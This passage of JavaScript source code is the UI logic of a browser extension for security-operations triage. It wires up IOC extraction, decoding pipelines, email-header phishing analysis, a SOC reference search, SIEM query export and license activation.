    setText(dom['decode-output-title'], `Pipeline Output (${state.pipelineSteps.length} steps)`);
  }

  state.lastDecodeOutput = res.output;
  setText(dom['decode-text-output'], res.output);

  clearEl(dom['pipeline-trace']);
  dom['pipeline-trace'].classList.remove('hidden');
  res.trace.forEach((entry, idx) => {
    dom['pipeline-trace'].appendChild(
      el('div', {
        className: 'trace-item',
        text: `${idx + 1}. ${entry.label || entry.step}: ${entry.ok ? entry.preview : `ERR ${entry.error}`}`,
      })
    );
  });
}

/* ==================== SOC TAB ==================== */

function switchSocView(view) {
  state.socView = view === 'ref' ? 'ref' : 'headers';
  document.querySelectorAll('.soc-subtabs [data-soc-view]').forEach((btn) => {
    const active = btn.dataset.socView === state.socView;
    btn.classList.toggle('active', active);
    btn.setAttribute('aria-selected', String(active));
  });
  if (dom['soc-view-headers']) {
    dom['soc-view-headers'].classList.toggle('hidden', state.socView !== 'headers');
    dom['soc-view-headers'].classList.toggle('active', state.socView === 'headers');
  }
  if (dom['soc-view-ref']) {
    dom['soc-view-ref'].classList.toggle('hidden', state.socView !== 'ref');
    dom['soc-view-ref'].classList.toggle('active', state.socView === 'ref');
  }
  if (state.socView === 'ref') {
    renderSocRef();
  }
}

function runHeaderAnalysis() {
  if (!dom['header-input'] || !dom['header-output-card']) return;
  const raw = dom['header-input'].value;
  clearEl(dom['header-auth-pills']);
  clearEl(dom['header-anomalies']);
  clearEl(dom['header-summary-table']);
  clearEl(dom['header-hops-list']);

  if (!raw.trim()) {
    dom['header-output-card'].classList.add('hidden');
    showToast('Paste raw RFC 822 email headers first');
    return;
  }

  try {
    const res = analyzeEmailHeaders(raw);
    dom['header-output-card'].classList.remove('hidden');

    for (const [proto, info] of Object.entries(res.auth || {})) {
      const status = String(info?.status || 'none').toLowerCase();
      const cls = status === 'pass' ? 'pass' : status === 'fail' ? 'fail' : status === 'warn' ? 'warn' : 'none';
      dom['header-auth-pills'].appendChild(
        el('div', {
          className: `auth-pill ${cls}`,
          title: info?.detail || '',
          text: `${proto.toUpperCase()}: ${status.toUpperCase()}`,
        })
      );
    }

    if (res.anomalies && res.anomalies.length) {
      for (const a of res.anomalies) {
        dom['header-anomalies'].appendChild(
          el('div', { className: `warn-pill ${a.level || 'warn'}`, text: a.message })
        );
      }
    } else {
      dom['header-anomalies'].appendChild(
        el('div', { className: 'warn-pill info', text: 'No header spoofing or routing anomalies detected.' })
      );
    }

    const s = res.summary || {};
    dom['header-summary-table'].appendChild(
      buildKvTable([
        ['From', s.from || s.fromEmail || '—'],
        ['Return-Path', s.returnPath || s.returnEmail || '—'],
        ['Reply-To', s.replyTo || s.replyEmail || '—'],
        ['To', s.to || '—'],
        ['Subject', s.subject || '—'],
        ['Date', s.date || '—'],
        ['Originating IP', s.originatingIp || '—'],
        ['Message-ID', s.messageId || '—'],
        ['SCL Score', s.scl != null && s.scl !== '' ? String(s.scl) : '—'],
        ['Parsed Headers', `${res.headerCount || 0} headers · ${res.extractedIocs?.counts?.total ?? 0} IOCs`],
      ])
    );

    if (res.hops && res.hops.length) {
      for (const h of res.hops) {
        const delayLabel =
          typeof h.delaySec === 'number' ? (h.delaySec >= 0 ? `+${h.delaySec}s` : `${h.delaySec}s`) : '';
        dom['header-hops-list'].appendChild(
          el(
            'div',
            { className: 'hop-card' },
            el(
              'div',
              { className: 'hop-top' },
              el('strong', { text: `Hop ${h.hop}` }),
              el(
                'div',
                { className: 'ioc-badges' },
                h.ip ? el('span', { className: 'type-badge type-ipv4', text: h.ip }) : null,
                delayLabel ? el('span', { className: 'count-badge', text: delayLabel }) : null
              )
            ),
            el('div', { text: `${h.from || '?'} → ${h.by || '?'}` }),
            h.timestampUtc ? el('div', { className: 'muted-text tiny', text: h.timestampUtc }) : null
          )
        );
      }
    } else {
      dom['header-hops-list'].appendChild(
        el('div', { className: 'muted-text tiny', text: 'No Received relay hop headers found.' })
      );
    }
  } catch (err) {
    dom['header-output-card'].classList.remove('hidden');
    dom['header-anomalies'].appendChild(
      el('div', { className: 'warn-pill danger', text: err?.message || String(err) })
    );
  }
}

function renderSocRef() {
  if (!dom['socref-categories'] || !dom['socref-list']) return;

  clearEl(dom['socref-categories']);
  for (const cat of SOC_REF_CATEGORIES) {
    dom['socref-categories'].appendChild(
      el('button', {
        type: 'button',
        className: `chip${state.socRefCat === cat.id ? ' active' : ''}`,
        text: cat.label,
        onClick: () => {
          state.socRefCat = cat.id;
          renderSocRef();
        },
      })
    );
  }

  const results = searchSocRef(state.socRefQuery, state.socRefCat);
  setText(dom['socref-count'], `${results.length} matching reference ${results.length === 1 ? 'entry' : 'entries'}`);

  clearEl(dom['socref-list']);
  if (!results.length) {
    dom['socref-list'].appendChild(
      el('div', { className: 'empty-state', text: 'No matching Windows Event IDs, Sysmon IDs, MITRE, or LOLBins found.' })
    );
    return;
  }

  for (const entry of results) {
    const catObj = SOC_REF_CATEGORIES.find((c) => c.id === entry.cat);
    dom['socref-list'].appendChild(
      el(
        'div',
        { className: 'socref-card' },
        el(
          'div',
          { className: 'socref-top' },
          el('span', { className: 'socref-id', text: entry.id }),
          el(
            'div',
            { className: 'ioc-badges' },
            catObj ? el('span', { className: 'type-badge', text: catObj.label }) : null,
            entry.meta ? el('span', { className: 'count-badge', text: entry.meta }) : null
          )
        ),
        el('div', { className: 'socref-title', text: entry.title }),
        el('div', { className: 'muted-text', text: entry.summary }),
        entry.tip ? el('div', { className: 'socref-tip', text: `Triage Tip: ${entry.tip}` }) : null
      )
    );
  }
}

/* ==================== QUERIES TAB ==================== */

function getQuerySourceItems() {
  const visible = getFilteredIocs();
  if (state.selectedIds.size > 0) {
    return state.extraction.items.filter((i) => state.selectedIds.has(i.id));
  }
  return visible;
}

function getSelectedCaseActions() {
  if (!dom['case-actions-grid']) return [];
  return Array.from(
    dom['case-actions-grid'].querySelectorAll('input[type="checkbox"]:checked')
  )
    .map((chk) => (chk.value && chk.value !== 'on' ? chk.value : chk.parentElement?.textContent?.trim() || ''))
    .filter(Boolean);
}

function getQueryOutputForFormat(format, items) {
  const meta = {
    source: state.sourceLabel,
    timestamp: new Date().toISOString(),
    includeAttribution: state.includeAttribution,
  };
  const overrides = state.prefs.fieldOverrides;
  if (format === 'splunk') return buildSplunkQuery(items, overrides.splunk);
  if (format === 'kql') return buildKqlQuery(items, overrides.kql);
  if (format === 'elastic') return buildElasticQuery(items, overrides.elastic);
  if (format === 'crowdstrike') return buildCrowdStrikeQuery(items, overrides.crowdstrike);
  if (format === 'casenotes') {
    return buildCaseNotes(
      items,
      {
        caseId: dom['case-id-input']?.value || '',
        verdict: dom['case-verdict-select']?.value || '',
        severity: dom['case-severity-select']?.value || '',
        hostUser: dom['case-host-input']?.value || '',
        summary: dom['case-summary-input']?.value || '',
        actions: getSelectedCaseActions(),
        timestamp: meta.timestamp,
      },
      { includeAttribution: state.includeAttribution }
    );
  }
  if (format === 'markdown') return exportMarkdownReport(items, meta);
  if (format === 'csv') return exportCsv(items, { defanged: state.defangDisplay });
  if (format === 'json') return exportJson(items, meta);
  return '';
}

function renderFieldOverridesDrawer() {
  const pro = currentIsPro();
  clearEl(dom['field-overrides-body']);

  const fmt = state.queryFormat;
  if (!['splunk', 'kql', 'elastic', 'crowdstrike'].includes(fmt)) {
    dom['field-overrides-drawer'].classList.add('hidden');
    return;
  }
  dom['field-overrides-drawer'].classList.remove('hidden');

  const currentMap = state.prefs.fieldOverrides[fmt] || DEFAULT_FIELD_MAP[fmt];
  for (const [key, val] of Object.entries(currentMap)) {
    const input = el('input', {
      type: 'text',
      className: 'text-input compact',
      value: val,
      disabled: !pro,
      onChange: async (e) => {
        state.prefs.fieldOverrides[fmt][key] = e.target.value;
        await savePrefs();
        renderQueriesTab();
      },
    });
    dom['field-overrides-body'].appendChild(
      el('div', {}, el('label', { className: 'field-label', text: `${fmt.toUpperCase()} · ${key}` }), input)
    );
  }
  if (!pro) {
    dom['field-overrides-body'].appendChild(
      el('span', { className: 'muted-text tiny', text: 'Custom SIEM field mapping is unlocked in Pro.' })
    );
  }
}

function renderQueriesTab() {
  const sourceItems = getQuerySourceItems();
  const limits = currentLimits();
  const pro = currentIsPro();
  const capped = !pro && sourceItems.length > limits.maxQueryIocs;
  const activeItems = capped ? sourceItems.slice(0, limits.maxQueryIocs) : sourceItems;

  setText(
    dom['queries-source-summary'],
    state.selectedIds.size > 0
      ? `Using ${sourceItems.length} selected IOCs`
      : `Using ${sourceItems.length} extracted IOCs`
  );

  if (capped) {
    dom['queries-free-banner'].classList.remove('hidden');
    setText(dom['queries-cap-title'], `Free limit: ${limits.maxQueryIocs} of ${sourceItems.length} IOCs`);
    setText(dom['queries-cap-desc'], `Unlock Pro (${CONFIG.PRO_PRICE_DISPLAY}) for unlimited SIEM queries & bulk exports.`);
  } else {
    dom['queries-free-banner'].classList.add('hidden');
  }

  dom['query-format-tabs'].querySelectorAll('.chip').forEach((btn) => {
    btn.classList.toggle('active', btn.dataset.format === state.queryFormat);
  });

  if (dom['case-notes-form']) {
    dom['case-notes-form'].classList.toggle('hidden', state.queryFormat !== 'casenotes');
  }

  const labelMap = {
    splunk: 'Splunk SPL Output',
    kql: 'Microsoft Sentinel / Defender KQL Output',
    elastic: 'Elastic / Kibana KQL Output',
    crowdstrike: 'CrowdStrike Falcon LogScale / FQL Output',
    casenotes: '5 Ws Case Escalation / Closure Notes',
    markdown: 'Markdown Incident Report',
    csv: 'CSV Export',
    json: 'JSON Export',
  };
  setText(dom['query-output-label'], labelMap[state.queryFormat] || 'Output');

  const output = getQueryOutputForFormat(state.queryFormat, activeItems);
  setText(dom['query-output'], output);
  renderFieldOverridesDrawer();
}

function downloadCurrentQuery() {
  const extMap = {
    splunk: 'spl',
    kql: 'kql',
    elastic: 'kql.txt',
    crowdstrike: 'fql.txt',
    casenotes: 'md',
    markdown: 'md',
    csv: 'csv',
    json: 'json',
  };
  const content = dom['query-output'].textContent || '';
  const blob = new Blob([content], { type: 'text/plain;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `triagedeck-export.${extMap[state.queryFormat] || 'txt'}`;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
  showToast('Export downloaded');
}

/* ==================== SETTINGS TAB ==================== */

async function renderSitePermissionStatus() {
  const row = dom['site-perm-row'];
  const statusEl = dom['site-perm-status'];
  const btn = dom['btn-site-perm-toggle'];
  if (!row || !statusEl || !btn) return;

  if (typeof chrome === 'undefined' || !chrome?.permissions?.contains) {
    row.classList.add('hidden');
    return;
  }

  row.classList.remove('hidden');
  const granted = await chrome.permissions.contains({ origins: SITE_SCAN_ORIGINS }).catch(() => false);
  setText(
    statusEl,
    granted
      ? 'Runtime Scan Access: Enabled (can scan any switched HTTP/HTTPS tab in 1 click)'
      : 'Runtime Scan Access: Off until needed (uses activeTab on toolbar/context click)'
  );
  setText(btn, granted ? 'Revoke Access' : 'Enable 1-Click Scan');
  btn.dataset.granted = granted ? '1' : '0';
}

function renderSettingsTab() {
  renderPlanStatus();
  renderSitePermissionStatus();

  if (state.license?.key && !dom['license-key-input'].value) {
    dom['license-key-input'].value = state.license.key;
  }

  // Built-in providers toggles
  clearEl(dom['builtin-providers-list']);
  const disabledSet = new Set(state.prefs.disabledProviders);
  for (const prov of BUILTIN_PROVIDERS) {
    const chk = el('input', {
      type: 'checkbox',
      checked: !disabledSet.has(prov.id),
      onChange: async (e) => {
        if (e.target.checked) {
          state.prefs.disabledProviders = state.prefs.disabledProviders.filter((id) => id !== prov.id);
        } else if (!state.prefs.disabledProviders.includes(prov.id)) {
          state.prefs.disabledProviders.push(prov.id);
        }
        await savePrefs();
        renderExtractView();
      },
    });
    dom['builtin-providers-list'].appendChild(
      el(
        'label',
        { className: 'provider-toggle-item' },
        chk,
        el('span', { text: prov.name }),
        prov.tier === 'pro' && !CONFIG.FREE_LAUNCH_MODE
          ? el('span', { className: 'pro-tag', text: 'PRO' })
          : null
      )
    );
  }

  // Custom provider type checkboxes
  if (!dom['custom-provider-types'].hasChildNodes()) {
    const types = ['ipv4', 'ipv6', 'domain', 'url', 'md5', 'sha1', 'sha256', 'cve', 'mitre'];
    for (const t of types) {
      dom['custom-provider-types'].appendChild(
        el(
          'label',
          { className: 'toggle-inline' },
          el('input', { type: 'checkbox', value: t, checked: t === 'ipv4' || t === 'domain' }),
          el('span', { text: t.toUpperCase() })
        )
      );
    }
  }

  // Custom providers list
  clearEl(dom['custom-providers-list']);
  if (!state.prefs.customProviders.length) {
    dom['custom-providers-list'].appendChild(
      el('span', { className: 'muted-text tiny', text: 'No custom lookup templates added yet.' })
    );
  } else {
    for (const cp of state.prefs.customProviders) {
      dom['custom-providers-list'].appendChild(
        el(
          'div',
          { className: 'custom-provider-item' },
          el(
            'div',
            {},
            el('strong', { text: cp.name }),
            el('div', { className: 'muted-text tiny', text: cp.template })
          ),
          el('button', {
            type: 'button',
            className: 'btn btn-ghost btn-xs',
            text: 'Delete',
            onClick: async () => {
              state.prefs.customProviders = state.prefs.customProviders.filter((p) => p.id !== cp.id);
              await savePrefs();
              renderSettingsTab();
              renderExtractView();
            },
          })
        )
      );
    }
  }
}

async function ensurePolarPermission() {
  if (typeof chrome === 'undefined' || !chrome?.permissions?.request) return true;
  try {
    return await chrome.permissions.request({ origins: ['https://api.polar.sh/*'] });
  } catch {
    return false;
  }
}

/* ==================== PENDING CONTEXT MENU ACTIONS ==================== */

async function handlePendingAction(action) {
  if (!action || !action.type) return;
  if (action.type === 'extract' && action.text) {
    switchTab('extract');
    dom['extract-input'].value = action.text;
    runExtraction(action.text, 'Context Selection');
  } else if (action.type === 'decode' && action.text) {
    switchTab('decode');
    dom['decode-input'].value = action.text;
    state.decodeInput = action.text;
    renderAutoDetect();
    const suggestions = autoDetectInput(action.text);
    if (suggestions.length > 0) runDecodeOperation(suggestions[0].id);
  } else if (action.type === 'scan-tab') {
    switchTab('extract');
    await scanActiveTab(action.tabId ?? null);
  }
}

/* ==================== EVENTS & INIT ==================== */

function applyTheme(theme) {
  document.documentElement.setAttribute('data-theme', theme === 'light' ? 'light' : 'dark');
}

function wireEvents() {
  document.querySelectorAll('.tab-btn').forEach((btn) => {
    btn.addEventListener('click', () => switchTab(btn.dataset.tab));
  });

  dom['plan-pill'].addEventListener('click', () => switchTab('settings'));
  dom['status-banner-close'].addEventListener('click', hideBanner);

  dom['theme-toggle'].addEventListener('click', async () => {
    state.prefs.theme = state.prefs.theme === 'dark' ? 'light' : 'dark';
    applyTheme(state.prefs.theme);
    await savePrefs();
  });

  // Extract tab events
  dom['btn-scan-tab'].addEventListener('click', () => scanActiveTab());

  dom['btn-paste-extract'].addEventListener('click', async () => {
    try {
      const txt = await navigator.clipboard.readText();
      dom['extract-input'].value = txt;
      runExtraction(txt, 'Clipboard');
      showToast('Pasted and extracted');
    } catch {
      showBanner('Browser blocked automatic clipboard read. Press Ctrl+V / Cmd+V directly in the text box.', 'warn');
      dom['extract-input'].focus();
    }
  });

  dom['btn-sample-extract'].addEventListener('click', () => {
    dom['extract-input'].value = SAMPLE_ALERT;
    runExtraction(SAMPLE_ALERT, 'Sample Incident Alert');
    showToast('Sample incident loaded');
  });

  dom['btn-clear-extract'].addEventListener('click', () => {
    dom['extract-input'].value = '';
    state.selectedIds.clear();
    runExtraction('', 'Manual Input');
  });

  dom['btn-toggle-input'].addEventListener('click', () => {
    const collapsed = dom['extract-input'].classList.toggle('collapsed');
    setText(dom['btn-toggle-input'], collapsed ? 'Expand' : 'Collapse');
  });

  let extractDebounce = null;
  dom['extract-input'].addEventListener('input', (e) => {
    clearTimeout(extractDebounce);
    extractDebounce = setTimeout(() => {
      runExtraction(e.target.value, 'Manual Input');
    }, 120);
  });

  dom['ioc-search'].addEventListener('input', (e) => {
    state.searchQuery = e.target.value;
    renderExtractView();
  });

  dom['toggle-defang'].addEventListener('change', (e) => {
    state.defangDisplay = e.target.checked;
    renderExtractView();
  });

  dom['toggle-hide-private'].addEventListener('change', (e) => {
    state.hidePrivate = e.target.checked;
    renderExtractView();
  });

  if (dom['toggle-unwrap-links']) {
    dom['toggle-unwrap-links'].addEventListener('change', (e) => {
      state.unwrapLinks = e.target.checked;
      if (dom['extract-input'].value) {
        runExtraction(dom['extract-input'].value, state.sourceLabel);
      } else {
        renderExtractView();
      }
    });
  }

  dom['toggle-select-all'].addEventListener('change', (e) => {
    const visible = getFilteredIocs();
    if (e.target.checked) {
      visible.forEach((i) => state.selectedIds.add(i.id));
    } else {
      visible.forEach((i) => state.selectedIds.delete(i.id));
    }
    renderExtractView();
  });

  dom['btn-copy-all'].addEventListener('click', () => {
    const items = getFilteredIocs();
    if (!items.length) return showToast('No IOCs to copy');
    const out = items.map((i) => (state.defangDisplay ? i.defanged : i.value)).join('\n');
    copyText(out, `Copied ${items.length} IOCs`);
  });

  dom['btn-copy-selected'].addEventListener('click', () => {
    const items = state.extraction.items.filter((i) => state.selectedIds.has(i.id));
    if (!items.length) return showToast('Select at least one IOC first');
    const out = items.map((i) => (state.defangDisplay ? i.defanged : i.value)).join('\n');
    copyText(out, `Copied ${items.length} selected IOCs`);
  });

  dom['btn-batch-lookup'].addEventListener('click', () => {
    const pro = currentIsPro();
    if (!pro) {
      showBanner(`Batch Lookup (up to ${CONFIG.PRO_LIMITS.maxBatchTabs} tabs at once) is a Pro feature.`, 'warn');
      switchTab('settings');
      return;
    }
    const items = getQuerySourceItems();
    if (!items.length) return showToast('Extract or select IOCs first');
    const vt = BUILTIN_PROVIDERS.find((p) => p.id === 'virustotal');
    let opened = 0;
    for (const item of items) {
      if (opened >= CONFIG.PRO_LIMITS.maxBatchTabs) break;
      const url = buildLookupUrl(vt, item);
      if (url) {
        openExternalUrl(url);
        opened += 1;
      }
    }
    showToast(`Opened ${opened} lookup tab(s)`);
  });

  dom['btn-send-queries'].addEventListener('click', () => switchTab('queries'));

  // Decode tab events
  dom['decode-input'].addEventListener('input', (e) => {
    state.decodeInput = e.target.value;
    renderAutoDetect();
  });

  dom['btn-decode-paste'].addEventListener('click', async () => {
    try {
      const txt = await navigator.clipboard.readText();
      dom['decode-input'].value = txt;
      state.decodeInput = txt;
      renderAutoDetect();
    } catch {
      showBanner('Clipboard read blocked — paste directly with Ctrl+V / Cmd+V.', 'warn');
      dom['decode-input'].focus();
    }
  });

  dom['btn-decode-sample-jwt'].addEventListener('click', () => {
    dom['decode-input'].value = SAMPLE_JWT;
    state.decodeInput = SAMPLE_JWT;
    renderAutoDetect();
    runDecodeOperation('jwt');
  });

  dom['btn-decode-sample-cidr'].addEventListener('click', () => {
    dom['decode-input'].value = '10.24.0.0/22';
    state.decodeInput = '10.24.0.0/22';
    renderAutoDetect();
    runDecodeOperation('cidr');
  });

  if (dom['btn-decode-sample-ps']) {
    dom['btn-decode-sample-ps'].addEventListener('click', () => {
      dom['decode-input'].value = SAMPLE_POWERSHELL;
      state.decodeInput = SAMPLE_POWERSHELL;
      renderAutoDetect();
      runDecodeOperation('powershell');
    });
  }

  dom['btn-decode-clear'].addEventListener('click', () => {
    dom['decode-input'].value = '';
    state.decodeInput = '';
    state.lastDecodeOutput = '';
    dom['decode-output-card'].classList.add('hidden');
    dom['pipeline-trace'].classList.add('hidden');
    renderAutoDetect();
  });

  document.querySelectorAll('[data-decode-op]').forEach((btn) => {
    btn.addEventListener('click', () => runDecodeOperation(btn.dataset.decodeOp));
  });

  dom['btn-decode-copy'].addEventListener('click', () => {
    if (!state.lastDecodeOutput) return showToast('Nothing to copy');
    copyText(state.lastDecodeOutput, 'Output copied');
  });

  dom['btn-decode-swap'].addEventListener('click', () => {
    if (!state.lastDecodeOutput) return;
    dom['decode-input'].value = state.lastDecodeOutput;
    state.decodeInput = state.lastDecodeOutput;
    renderAutoDetect();
  });

  dom['btn-decode-extract'].addEventListener('click', () => {
    const text = state.lastDecodeOutput || dom['decode-input'].value;
    if (!text) return;
    dom['extract-input'].value = text;
    runExtraction(text, 'Decoded Output');
    switchTab('extract');
  });

  // Pipeline steps dropdown
  for (const step of RECIPE_STEPS) {
    dom['pipeline-step-select'].appendChild(el('option', { value: step.id, text: step.label }));
  }

  dom['btn-pipeline-add'].addEventListener('click', () => {
    state.pipelineSteps.push(dom['pipeline-step-select'].value);
    renderPipeline();
  });

  dom['btn-pipeline-run'].addEventListener('click', executePipeline);

  dom['btn-recipe-save'].addEventListener('click', async () => {
    if (!currentIsPro()) {
      showBanner(`Saving custom recipes is a Pro feature (${CONFIG.PRO_PRICE_DISPLAY}).`, 'warn');
      switchTab('settings');
      return;
    }
    const name = dom['recipe-name-input'].value.trim();
    if (!name || !state.pipelineSteps.length) {
      return showToast('Enter a recipe name and add at least one step');
    }
    state.prefs.savedRecipes.push({
      id: `rec_${Date.now()}`,
      name,
      steps: [...state.pipelineSteps],
    });
    dom['recipe-name-input'].value = '';
    await savePrefs();
    renderPipeline();
    showToast('Recipe saved');
  });

  // SOC tab events
  document.querySelectorAll('.soc-subtabs [data-soc-view]').forEach((btn) => {
    btn.addEventListener('click', () => switchSocView(btn.dataset.socView));
  });

  if (dom['btn-header-analyze']) {
    dom['btn-header-analyze'].addEventListener('click', runHeaderAnalysis);
  }

  if (dom['btn-header-paste']) {
    dom['btn-header-paste'].addEventListener('click', async () => {
      try {
        const txt = await navigator.clipboard.readText();
        dom['header-input'].value = txt;
        runHeaderAnalysis();
        showToast('Headers pasted and analyzed');
      } catch {
        showBanner('Clipboard read blocked — paste raw email headers with Ctrl+V / Cmd+V.', 'warn');
        dom['header-input']?.focus();
      }
    });
  }

  if (dom['btn-header-sample']) {
    dom['btn-header-sample'].addEventListener('click', () => {
      dom['header-input'].value = SAMPLE_PHISH_HEADERS;
      runHeaderAnalysis();
      showToast('Sample phishing headers loaded');
    });
  }

  if (dom['btn-header-clear']) {
    dom['btn-header-clear'].addEventListener('click', () => {
      dom['header-input'].value = '';
      clearEl(dom['header-auth-pills']);
      clearEl(dom['header-anomalies']);
      clearEl(dom['header-summary-table']);
      clearEl(dom['header-hops-list']);
      dom['header-output-card']?.classList.add('hidden');
    });
  }

  if (dom['btn-header-extract-iocs']) {
    dom['btn-header-extract-iocs'].addEventListener('click', () => {
      const raw = dom['header-input']?.value || '';
      if (!raw.trim()) return showToast('Analyze raw email headers first');
      dom['extract-input'].value = raw;
      runExtraction(raw, 'Email Headers');
      switchTab('extract');
      showToast(`Extracted ${state.extraction.counts.total} IOCs from email headers`);
    });
  }

  let socRefDebounce = null;
  if (dom['socref-search']) {
    dom['socref-search'].addEventListener('input', (e) => {
      clearTimeout(socRefDebounce);
      socRefDebounce = setTimeout(() => {
        state.socRefQuery = e.target.value;
        renderSocRef();
      }, 90);
    });
  }

  // Queries tab events
  dom['btn-queries-back'].addEventListener('click', () => switchTab('extract'));
  dom['btn-queries-unlock'].addEventListener('click', () => switchTab('settings'));

  dom['query-format-tabs'].querySelectorAll('.chip').forEach((btn) => {
    btn.addEventListener('click', () => {
      state.queryFormat = btn.dataset.format;
      renderQueriesTab();
    });
  });

  if (dom['case-notes-form']) {
    dom['case-notes-form'].addEventListener('input', () => renderQueriesTab());
    dom['case-notes-form'].addEventListener('change', (e) => {
      if (e.target === dom['case-attribution-toggle']) {
        state.includeAttribution = e.target.checked;
      }
      renderQueriesTab();
    });
  }

  if (dom['case-attribution-toggle']) {
    dom['case-attribution-toggle'].addEventListener('change', (e) => {
      state.includeAttribution = e.target.checked;
      renderQueriesTab();
    });
  }

  dom['btn-query-copy'].addEventListener('click', () => {
    copyText(dom['query-output'].textContent || '', 'Query/Export copied');
  });
  dom['btn-query-download'].addEventListener('click', downloadCurrentQuery);

  // Settings tab events
  dom['toggle-dev-pro'].addEventListener('change', async (e) => {
    state.devPreviewPro = e.target.checked;
    await storage.set(DEV_PREVIEW_STORAGE_KEY, state.devPreviewPro);
    renderPlanStatus();
    renderExtractView();
    renderQueriesTab();
    showToast(state.devPreviewPro ? 'Dev Preview Pro enabled' : 'Dev Preview Pro disabled');
  });

  dom['btn-buy-pro'].addEventListener('click', () => openExternalUrl(CONFIG.POLAR_CHECKOUT_URL));

  dom['btn-license-activate'].addEventListener('click', async () => {
    const key = dom['license-key-input'].value.trim();
    const granted = await ensurePolarPermission();
    if (!granted) {
      showBanner('Permission to contact api.polar.sh is required to activate your license key.', 'warn');
      return;
    }
    const res = await activateLicense(key, { config: CONFIG, storage });
    if (!res.ok) {
      showBanner(res.error || 'License activation failed.', 'error');
      return;
    }
    state.license = res.license;
    renderPlanStatus();
    renderExtractView();
    showBanner('TriageDeck Pro activated! All Pro features are now unlocked.');
  });

  dom['btn-license-validate'].addEventListener('click', async () => {
    const granted = await ensurePolarPermission();
    if (!granted) return;
    const res = await validateLicense({ config: CONFIG, storage, force: true });
    state.license = res.license || null;
    renderPlanStatus();
    renderExtractView();
    if (res.isPro) {
      showToast(res.offlineGrace ? 'Offline grace active' : 'License valid');
    } else {
      showBanner(res.error || 'No active license found.', 'warn');
    }
  });

  dom['btn-license-deactivate'].addEventListener('click', async () => {
    await deactivateLicense({ config: CONFIG, storage });
    state.license = null;
    dom['license-key-input'].value = '';
    renderPlanStatus();
    renderExtractView();
    showToast('License deactivated from this browser');
  });

  dom['btn-add-custom-provider'].addEventListener('click', async () => {
    if (!currentIsPro()) {
      showBanner(`Custom Lookup URLs require Pro (${CONFIG.PRO_PRICE_DISPLAY}).`, 'warn');
      return;
    }
    const checkedTypes = Array.from(
      dom['custom-provider-types'].querySelectorAll('input[type="checkbox"]:checked')
    ).map((i) => i.value);

    const check = validateCustomProvider({
      name: dom['custom-provider-name'].value,
      template: dom['custom-provider-url'].value,
      supportedTypes: checkedTypes,
    });
    if (!check.ok) {
      showBanner(check.error, 'error');
      return;
    }
    state.prefs.customProviders.push(check.provider);
    dom['custom-provider-name'].value = '';
    dom['custom-provider-url'].value = '';
    await savePrefs();
    renderSettingsTab();
    renderExtractView();
    showToast('Custom lookup added');
  });

  dom['btn-site-perm-toggle']?.addEventListener('click', async () => {
    if (typeof chrome === 'undefined' || !chrome?.permissions) return;
    const isGranted = dom['btn-site-perm-toggle'].dataset.granted === '1';
    if (isGranted) {
      await chrome.permissions.remove({ origins: SITE_SCAN_ORIGINS }).catch(() => false);
      showToast('Runtime site scan access revoked');
    } else {
      const ok = await chrome.permissions.request({ origins: SITE_SCAN_ORIGINS }).catch(() => false);
      showToast(ok ? 'Runtime site scan access enabled' : 'Site scan access not granted');
    }
    await renderSitePermissionStatus();
  });

  if (typeof chrome !== 'undefined' && chrome?.runtime?.onMessage) {
    chrome.runtime.onMessage.addListener((msg) => {
      if (msg?.type === 'PENDING_ACTION' && msg.payload) {
        storage.remove(PENDING_ACTION_KEY).catch(() => {});
        handlePendingAction(msg.payload);
      }
    });
  }
}

async function init() {
  cacheDom();

  const savedPrefs = await storage.get(PREFS_KEY);
  if (savedPrefs && typeof savedPrefs === 'object') {
    state.prefs = {
      ...state.prefs,
      ...savedPrefs,
      fieldOverrides: {
        splunk: { ...DEFAULT_FIELD_MAP.splunk, ...(savedPrefs.fieldOverrides?.splunk || {}) },
        kql: { ...DEFAULT_FIELD_MAP.kql, ...(savedPrefs.fieldOverrides?.kql || {}) },
        elastic: { ...DEFAULT_FIELD_MAP.elastic, ...(savedPrefs.fieldOverrides?.elastic || {}) },
        crowdstrike: { ...DEFAULT_FIELD_MAP.crowdstrike, ...(savedPrefs.fieldOverrides?.crowdstrike || {}) },
      },
    };
  }
  applyTheme(state.prefs.theme);

  if (dom['toggle-unwrap-links']) {
    dom['toggle-unwrap-links'].checked = state.unwrapLinks;
  }
  if (dom['case-attribution-toggle']) {
    dom['case-attribution-toggle'].checked = state.includeAttribution;
  }
  if (dom['case-actions-grid'] && dom['case-actions-grid'].querySelectorAll('input[type="checkbox"]').length === 0) {
    const defaultActions = [
      'Isolated host',
      'Reset user creds',
      'Blocked IOCs',
      'Quarantined email',
      'Preserved artifacts',
      'Escalated to Tier 2',
    ];
    for (const act of defaultActions) {
      dom['case-actions-grid'].appendChild(
        el(
          'label',
          { className: 'toggle-inline' },
          el('input', { type: 'checkbox', value: act }),
          el('span', { text: act })
        )
      );
    }
  }

  state.license = await storage.get(LICENSE_STORAGE_KEY, null);
  state.devPreviewPro = Boolean(await storage.get(DEV_PREVIEW_STORAGE_KEY, false));

  // Background silent license revalidation if TTL expired and host permission already granted
  if (state.license?.key && CONFIG.POLAR_ORGANIZATION_ID) {
    const age = Date.now() - (state.license.validatedAt || 0);
    if (age >= CONFIG.LICENSE_REVALIDATE_MS) {
      const canFetch = typeof chrome === 'undefined' || !chrome?.permissions?.contains
        ? true
        : await chrome.permissions.contains({ origins: ['https://api.polar.sh/*'] }).catch(() => false);
      if (canFetch) {
        const res = await validateLicense({ config: CONFIG, storage });
        state.license = res.license || null;
      }
    }
  }

  wireEvents();
  renderPlanStatus();
  renderExtractView();
  renderPipeline();
  switchSocView(state.socView);
  renderSocRef();
  renderQueriesTab();
  renderSettingsTab();

  // Check if background service worker queued a context menu action while opening the side panel
  const pending = await storage.get(PENDING_ACTION_KEY, null);
  if (pending && Date.now() - (pending.timestamp || 0) < 15000) {
    await storage.remove(PENDING_ACTION_KEY);
    await handlePendingAction(pending);
  }
}

init();
